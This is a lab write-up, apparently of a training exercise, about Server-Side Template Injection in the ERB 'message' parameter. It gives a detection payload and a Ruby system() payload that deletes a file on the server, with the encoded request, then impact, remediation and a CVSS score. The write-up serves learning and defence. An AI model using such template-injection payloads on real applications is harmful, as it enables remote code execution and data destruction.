# Title: Server-Side Template Injection (SSTI) in Product Message Parameter Leading to RCE

## Description
The application is vulnerable to Server-Side Template Injection. User-controllable input (the `message` parameter on the "unsatisfactory product" view) is embedded directly into a server-side template (ERB / Ruby) that is then rendered. Because the input is treated as template code rather than data, an attacker can inject template expressions that the engine evaluates server-side, ultimately achieving Remote Code Execution.

## Steps to Exploit
1. Navigate to a product and follow the link that views the product (the page loads via a URL containing the `message` parameter).
2. Observe that the value of `message` is reflected and rendered.
3. Confirm the template engine evaluates expressions by injecting a mathematical payload: `${7*7}` / `<%= 7*7 %>` and observing `49` in the output.
4. Identify the engine as ERB (Ruby).
5. Inject a Ruby command-execution payload to delete the target file.

## Proof of Concept

**Detection Payload:**
```
<%= 7*7 %>
```
Renders as `49`, confirming server-side evaluation.

**Exploitation Payload (URL-encoded in `message`):**
```
<%= system("rm /home/carlos/morale.txt") %>
```

**Example Request:**
```
GET /?message=<%25%3d+system("rm+/home/carlos/morale.txt")+%25> HTTP/1.1
```

The ERB engine executes the embedded Ruby `system()` call on the server, deleting `/home/carlos/morale.txt` and solving the lab — demonstrating arbitrary command execution.

![4101](images/4101.png)
![4102](images/4102.png)
![4103](images/4103.png)

## Impact
- Remote Code Execution on the application server.
- Full read/write access to the server filesystem and environment.
- Disclosure of secrets, source code, and credentials.
- Lateral movement and full host/infrastructure compromise.
- Complete loss of confidentiality, integrity, and availability.

## Mitigation / Remediation
1. Do not allow user input to be concatenated into template source code.
2. Use "logic-less" templates (e.g., Mustache) or pass user input strictly as template data/variables, never as the template itself.
3. Execute template rendering in a sandboxed, locked-down environment.
4. Apply strict input validation.
5. Run the application with least privilege.

## CVSS Score
**CVSS v3.1 Score: 9.8 (Critical)**
**Vector:** `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`

### CVSS Justification
- **Attack Vector: Network** — Exploitable remotely via an HTTP request.
- **Attack Complexity: Low** — A single template payload achieves execution.
- **Privileges Required: None** — No authentication required.
- **User Interaction: None** — No user action required.
- **Scope: Unchanged** — Execution within the application host context.
- **Confidentiality Impact: High** — Arbitrary file/secret disclosure.
- **Integrity Impact: High** — Arbitrary file modification/deletion.
- **Availability Impact: High** — Host disruption/destruction possible.
